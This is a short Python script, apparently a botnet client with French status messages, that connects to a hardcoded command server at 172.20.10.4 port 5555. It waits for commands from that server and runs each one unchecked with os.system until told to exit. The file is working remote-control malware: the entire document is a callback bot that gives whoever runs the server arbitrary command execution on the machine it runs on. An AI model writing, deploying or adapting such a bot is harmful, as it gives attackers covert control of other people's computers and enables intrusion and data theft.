import socket
import sys
import os

class Bot:
    def __init__(self, server_host="172.20.10.4", server_port=5555):
        self.server_host = server_host
        self.server_port = server_port
        self.bot_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

    def connect_to_server(self):
        try:
            self.bot_socket.connect((self.server_host, self.server_port))
            print(f"[+] Connecté au serveur {self.server_host}:{self.server_port}")
        except Exception as e:
            print(f"[-] Erreur de connexion: {e}")
            sys.exit(1)

    def listen_for_commands(self):
        while True:
            try:
                cmd = self.bot_socket.recv(1024).decode()
                if cmd:
                    print(f"[+] Commande reçue: {cmd}")
                    self.execute_command(cmd)
                else:
                    print("[-] Connexion perdue avec le serveur.")
                    break
            except Exception as e:
                print(f"[-] Erreur: {e}")
                break

    def execute_command(self, cmd):
        if cmd.lower() == "exit":
            print("[*] Fermeture du bot.")
            self.bot_socket.close()
            sys.exit(0)
        else:
            os.system(cmd)

    def start(self):
        self.connect_to_server()
        self.listen_for_commands()

if __name__ == "__main__":
    bot = Bot(server_host="172.20.10.4", server_port=5555)
    bot.start()
